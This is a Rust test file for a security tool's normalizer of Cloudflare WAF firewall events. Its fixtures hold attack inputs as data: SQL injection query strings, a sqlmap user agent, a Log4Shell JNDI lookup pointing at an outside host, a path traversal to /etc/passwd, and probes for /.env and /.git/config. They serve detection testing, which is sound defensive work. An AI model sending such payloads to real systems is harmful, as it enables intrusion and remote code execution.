//! Cloudflare's firewall events.

use crate::support::{attribute, read, with};
use ou_security::connector_normalizers::cloudflare::{
    self, is_recognized, is_security_relevant, CloudflareZone,
};
use ou_security::normalized_event::NormalizedEvent;
use serde_json::{json, Value};

const ATTACKER: &str = "35.205.11.131";
const ZONE: &str = "023e105f4ecef8ad9ca31a8372d0c353";

/// A managed rule's block of an SQL injection, as Cloudflare answers with it, with `changes`.
fn row(changes: Value) -> Value {
    with(
        json!({
            "action": "block",
            "source": "firewallManaged",
            "ruleId": "6179ae15870a4bb7b2d480d4843b323c",
            "rulesetId": "efb7b8c949ac4650a09736fc376e9aee",
            "description": "SQLi - Comment",
            "rayName": "8f2a1b3c4d5e6f70",
            "matchIndex": 0,
            "datetime": "2026-11-20T10:42:13Z",
            "clientIP": ATTACKER,
            "clientRequestHTTPHost": "shop.example.com",
            "clientRequestHTTPMethodName": "GET",
            "clientRequestPath": "/products",
            "clientRequestQuery": "?id=1%27%20or%201%3D1--",
            "clientRequestScheme": "https",
            "clientRequestHTTPProtocol": "HTTP/2",
            "userAgent": "sqlmap/1.7.2#stable (https://sqlmap.org)",
            "clientCountryName": "BE",
            "clientAsn": "396982",
            "clientASNDescription": "GOOGLE-CLOUD-PLATFORM",
            "edgeColoName": "BRU",
            "edgeResponseStatus": 403,
            "originResponseStatus": 0,
            "originatorRayName": "00",
            "ref": "",
            "sampleInterval": 1
        }),
        changes,
    )
}

/// A request of nobody's, `changes` saying what Cloudflare did with it.
fn plain(changes: Value) -> Value {
    with(
        row(json!({
            "source": "firewallCustom", "description": "", "ruleId": "",
            "clientRequestPath": "/login", "clientRequestQuery": "", "userAgent": "Mozilla/5.0"
        })),
        changes,
    )
}

fn event(row: &Value) -> NormalizedEvent {
    let zone = CloudflareZone {
        tag: ZONE.to_string(),
        name: "example.com".to_string(),
    };
    cloudflare::normalize(&read(row), &zone)
}

#[test]
fn a_managed_rules_block_is_http_activity_about_the_request_the_visitor_and_the_rule() {
    let event = event(&row(json!({})));
    assert_eq!(
        (event.class_uid, event.class_name.as_str()),
        (4002, "HTTP Activity")
    );
    assert_eq!(
        (event.category_uid, event.category_name.as_str()),
        (4, "Network Activity")
    );
    assert_eq!(event.activity_name, "GET");
    assert_eq!(event.status_name, "Blocked");
    assert_eq!(
        (event.vendor_name.as_str(), event.product_name.as_str()),
        ("Cloudflare", "Cloudflare WAF")
    );
    assert_eq!(event.rule_id, "6179ae15870a4bb7b2d480d4843b323c");
    assert_eq!(event.rule_name, "SQLi - Comment");
    assert_eq!(event.principal_ip, ATTACKER);
    assert_eq!(event.target_host, "shop.example.com");
    assert_eq!(event.target_resource, "/products?id=1%27%20or%201%3D1--");
    assert_eq!(event.request_outcome.as_deref(), Some("Rejected"));
    assert_eq!(event.severity_name, "Low");
    assert_eq!(
        (
            event.mitre_tactics.as_slice(),
            event.mitre_techniques.as_slice()
        ),
        (
            ["TA0001".to_string()].as_slice(),
            ["T1190".to_string()].as_slice()
        )
    );
    assert_eq!(event.time.to_rfc3339(), "2026-11-20T10:42:13+00:00");
    assert_eq!(event.observables, [ATTACKER, "shop.example.com"]);
    assert_eq!(event.message, format!("Cloudflare blocked GET shop.example.com/products?id=1%27%20or%201%3D1-- from {ATTACKER} (WAF managed rules: SQLi - Comment)"));
    assert_eq!(event.event_uid, format!("cloudflare:{ZONE}:8f2a1b3c4d5e6f70:0:firewallManaged:6179ae15870a4bb7b2d480d4843b323c:block"));
    for (key, value) in [
        ("http.request.method", Some("GET")),
        (
            "url.original",
            Some("https://shop.example.com/products?id=1%27%20or%201%3D1--"),
        ),
        ("client.address", Some(ATTACKER)),
        (
            "user_agent.original",
            Some("sqlmap/1.7.2#stable (https://sqlmap.org)"),
        ),
        ("http.response.status_code", Some("403")),
        ("cloudflare.ray_id", Some("8f2a1b3c4d5e6f70")),
        ("cloudflare.zone.id", Some(ZONE)),
        ("cloudflare.zone.name", Some("example.com")),
        ("cloudflare.action", Some("block")),
        ("cloudflare.source", Some("firewallManaged")),
        (
            "cloudflare.rule.id",
            Some("6179ae15870a4bb7b2d480d4843b323c"),
        ),
        (
            "cloudflare.ruleset.id",
            Some("efb7b8c949ac4650a09736fc376e9aee"),
        ),
        ("cloudflare.rule.description", Some("SQLi - Comment")),
        ("cloudflare.client.country", Some("BE")),
        ("cloudflare.client.asn", Some("396982")),
        ("cloudflare.client.asn_name", Some("GOOGLE-CLOUD-PLATFORM")),
        ("cloudflare.edge.colo", Some("BRU")),
        ("cloudflare.edge.status_code", Some("403")),
        ("cloudflare.match_index", Some("0")),
        ("cloudflare.sample_interval", Some("1")),
        ("oneuptime.edge.action", Some("blocked")),
        ("oneuptime.edge.sample_interval", Some("1")),
        ("web.attack.kind", Some("sql-injection")),
        ("disposition", Some("Blocked")),
        ("disposition_id", Some("2")),
        // The origin never saw it, and no request came before it: nothing is made up.
        ("cloudflare.origin.status_code", None),
        ("cloudflare.originator_ray_id", None),
        ("cloudflare.rule.ref", None),
    ] {
        assert_eq!(attribute(&event, key), value, "{key}");
    }
}

#[test]
fn what_cloudflare_did_says_how_far_the_request_got_and_how_much_it_matters() {
    let log = |status: i64| json!({ "action": "log", "originResponseStatus": status });
    for (changes, edge, disposition, outcome, severity) in [
        (
            json!({ "action": "managed_challenge" }),
            "challenged",
            "Challenge",
            Some("Rejected"),
            "Low",
        ),
        (
            json!({ "action": "jschallenge", "source": "securityLevel" }),
            "challenged",
            "Challenge",
            Some("Rejected"),
            "Low",
        ),
        (
            json!({ "action": "managed_challenge_non_interactive_solved", "originResponseStatus": 200 }),
            "passed-challenge",
            "Allowed",
            None,
            "Informational",
        ),
        (
            json!({ "action": "jschallenge_bypassed" }),
            "passed-challenge",
            "Allowed",
            None,
            "Informational",
        ),
        (
            json!({ "action": "challenge_failed" }),
            "blocked",
            "Blocked",
            Some("Rejected"),
            "Low",
        ),
        (
            json!({ "action": "connection_close", "source": "l7ddos" }),
            "blocked",
            "Dropped",
            Some("Rejected"),
            "Low",
        ),
        (log(200), "logged", "Logged", Some("Reached App"), "Medium"),
        (log(404), "logged", "Logged", Some("Rejected"), "Low"),
        // Answered from Cloudflare's cache: what became of it is not known.
        (log(0), "logged", "Logged", None, "Medium"),
        (
            json!({ "action": "skip", "originResponseStatus": 500 }),
            "let-through",
            "Allowed",
            Some("Errored"),
            "High",
        ),
        (
            json!({ "action": "log", "originResponseStatus": 404, "userAgent": "${jndi:ldap://203.0.113.9/a}" }),
            "logged",
            "Logged",
            Some("Rejected"),
            "High",
        ),
        (
            json!({ "action": "ai_labyrinth_served", "source": "botManagement" }),
            "other",
            "Other",
            None,
            "Low",
        ),
        (
            json!({ "action": "unknown" }),
            "other",
            "Unknown",
            None,
            "Low",
        ),
        (
            json!({ "action": "constructor" }),
            "other",
            "Other",
            None,
            "Low",
        ),
    ] {
        let event = event(&plain(changes.clone()));
        assert_eq!(
            attribute(&event, "oneuptime.edge.action"),
            Some(edge),
            "{changes}"
        );
        assert_eq!(event.status_name, disposition, "{changes}");
        assert_eq!(event.request_outcome.as_deref(), outcome, "{changes}");
        assert_eq!(event.severity_name, severity, "{changes}");
    }
}

#[test]
fn every_spelling_of_an_action_and_a_source_is_kept_as_the_field_reference_writes_it() {
    let usual = event(&plain(
        json!({ "action": "managedChallenge", "source": "rateLimit" }),
    ));
    for (action, source) in [
        ("managed_challenge", "ratelimit"),
        (" MANAGED_CHALLENGE ", "rate_limit"),
        ("managedchallenge", "RateLimit"),
    ] {
        let event = event(&plain(json!({ "action": action, "source": source })));
        assert_eq!(
            attribute(&event, "cloudflare.action"),
            Some("managedChallenge")
        );
        assert_eq!(attribute(&event, "cloudflare.source"), Some("rateLimit"));
        // Spelled another way it is the same event, not another.
        assert_eq!(event.event_uid, usual.event_uid);
        assert_eq!(event.rule_name, "Rate limiting rules");
    }
    for (source, kept, label) in [
        ("iprange", "ipRange", "IP Access rules (IP range)"),
        ("firewallmanaged", "firewallManaged", "WAF managed rules"),
        (
            "apishieldsequencemitigation",
            "apiShieldSequenceMitigation",
            "API Shield sequence mitigation",
        ),
        ("somethingNew", "somethingNew", "somethingNew"),
        ("", "", "Cloudflare"),
    ] {
        let event = event(&plain(
            json!({ "source": source, "action": "ai_labyrinth_served" }),
        ));
        assert_eq!(
            attribute(&event, "cloudflare.source").unwrap_or_default(),
            kept
        );
        assert_eq!(
            attribute(&event, "cloudflare.action"),
            Some("ai_labyrinth_served")
        );
        assert!(
            event.message.ends_with(&format!("({label})")),
            "{}",
            event.message
        );
    }
}

#[test]
fn only_what_looks_for_attacks_or_carries_one_is_named_by_attack() {
    for (changes, tactics, techniques) in [
        (json!({ "source": "ratelimit" }), vec![], vec![]),
        (
            json!({ "source": "l7ddos", "action": "connection_close" }),
            vec!["TA0040"],
            vec!["T1499"],
        ),
        (json!({ "source": "waf" }), vec!["TA0001"], vec!["T1190"]),
        (
            json!({ "action": "skip", "clientRequestPath": "/files/../../etc/passwd" }),
            vec!["TA0001"],
            vec!["T1190"],
        ),
    ] {
        let event = event(&plain(changes.clone()));
        assert_eq!(event.mitre_tactics, tactics, "{changes}");
        assert_eq!(event.mitre_techniques, techniques, "{changes}");
    }
    assert_eq!(
        event(&plain(json!({ "clientRequestHTTPMethodName": "post" }))).activity_name,
        "POST"
    );
}

#[test]
fn a_request_for_a_file_of_secrets_is_marked_when_it_was_refused_and_not_when_it_is_the_sites_own()
{
    let asked = |path: &str, action: &str, status: i64| {
        event(&plain(json!({
            "clientRequestPath": path, "action": action,
            "edgeResponseStatus": status, "originResponseStatus": status
        })))
    };
    for (event, path) in [
        (asked("/.env", "block", 0), Some("/.env")),
        (asked("/.git/config", "block", 0), Some("/.git")),
        (
            asked("/wp-login.php", "managed_challenge", 0),
            Some("/wp-admin"),
        ),
        (asked("/wp-admin/", "log", 404), Some("/wp-admin")),
        // A site's own admin page, its own failure, and an answer of the cache's.
        (asked("/wp-admin/", "log", 200), None),
        (asked("/wp-admin/", "log", 302), None),
        (asked("/wp-admin/", "log", 502), None),
        (asked("/wp-admin/", "log", 0), None),
        (asked("/blog/wp-admin-tips", "block", 0), None),
        (asked("/environment", "block", 0), None),
    ] {
        assert_eq!(
            attribute(&event, "web.sensitive_file.path"),
            path,
            "{}",
            event.message
        );
        let kind = path.map(|_| "sensitive-file");
        assert_eq!(
            attribute(&event, "web.attack.kind"),
            kind,
            "{}",
            event.message
        );
    }
    // An attack is what it is, whatever it was aimed at; and what was searched for was not asked for.
    let injection = event(&plain(
        json!({ "clientRequestPath": "/.env", "clientRequestQuery": "?id=1%27%20union%20select%201--" }),
    ));
    assert_eq!(
        attribute(&injection, "web.attack.kind"),
        Some("sql-injection")
    );
    assert_eq!(attribute(&injection, "web.sensitive_file.path"), None);
    let searched = event(&plain(
        json!({ "clientRequestPath": "/search", "clientRequestQuery": "?q=/.env" }),
    ));
    assert_eq!(attribute(&searched, "web.sensitive_file.path"), None);
}

#[test]
fn a_row_stands_for_as_many_requests_as_cloudflare_says() {
    for (interval, kept) in [
        (json!(10), "10"),
        (json!("3"), "3"),
        (json!(0), "1"),
        (json!(-3), "1"),
        (json!("x"), "1"),
        (Value::Null, "1"),
        (json!(2.5), "1"),
    ] {
        let sampled = event(&row(json!({ "sampleInterval": interval })));
        assert_eq!(
            attribute(&sampled, "oneuptime.edge.sample_interval"),
            Some(kept),
            "{interval}"
        );
        // Read again at another rate it is the same event.
        assert_eq!(sampled.event_uid, event(&row(json!({}))).event_uid);
    }
}

#[test]
fn a_target_is_read_with_its_query_however_it_is_given() {
    for (query, target) in [
        ("id=1", "/products?id=1"),
        ("?id=1", "/products?id=1"),
        ("", "/products"),
    ] {
        assert_eq!(
            event(&row(json!({ "clientRequestQuery": query }))).target_resource,
            target
        );
    }
}

#[test]
fn a_challenge_passed_names_the_request_that_was_challenged() {
    let passed = event(&plain(json!({
        "action": "managed_challenge_interactive_solved", "originatorRayName": "8f2a1b3c4d5e6f71"
    })));
    assert_eq!(
        attribute(&passed, "cloudflare.originator_ray_id"),
        Some("8f2a1b3c4d5e6f71")
    );
}

#[test]
fn an_event_is_known_by_its_ray_and_its_place_in_the_rules_else_by_what_it_says() {
    let blocked = event(&row(json!({})));
    let logged = event(&row(json!({ "action": "log", "matchIndex": 1 })));
    assert_ne!(blocked.event_uid, logged.event_uid);
    let without_ray = row(json!({ "rayName": "" }));
    let hashed = event(&without_ray).event_uid;
    assert!(hashed.starts_with("sha256:"), "{hashed}");
    assert_eq!(event(&without_ray).event_uid, hashed);
}

#[test]
fn what_is_no_firewall_event_and_what_is_nobodys_business_are_told_apart() {
    for (changes, is_event) in [
        (json!({}), true),
        (json!({ "rayName": "" }), true),
        (json!({ "action": "" }), false),
        (json!({ "datetime": "not a time" }), false),
        (json!({ "rayName": "", "clientIP": "" }), false),
    ] {
        assert_eq!(
            is_recognized(&read(&row(changes.clone()))),
            is_event,
            "{changes}"
        );
    }
    assert!(!is_recognized(&read(
        &json!({ "message": "error", "code": 1 })
    )));

    // What a rule of the customer's own let through is theirs, unless it carried an attack.
    for (changes, is_relevant) in [
        (json!({ "action": "skip" }), false),
        (
            json!({ "action": "allow", "clientRequestPath": "/.env" }),
            false,
        ),
        (
            json!({ "action": "skip", "clientRequestPath": "/files/../../etc/passwd" }),
            true,
        ),
        (
            json!({ "action": "skip", "wafAttackScoreClass": "likely_attack" }),
            true,
        ),
        (
            json!({ "action": "skip", "wafAttackScoreClass": "clean" }),
            false,
        ),
        (json!({ "action": "block" }), true),
        (json!({ "action": "managed_challenge_bypassed" }), true),
        (json!({ "action": "log" }), true),
        (json!({ "action": "ai_labyrinth_served" }), true),
    ] {
        assert_eq!(
            is_security_relevant(&read(&plain(changes.clone()))),
            is_relevant,
            "{changes}"
        );
    }
}
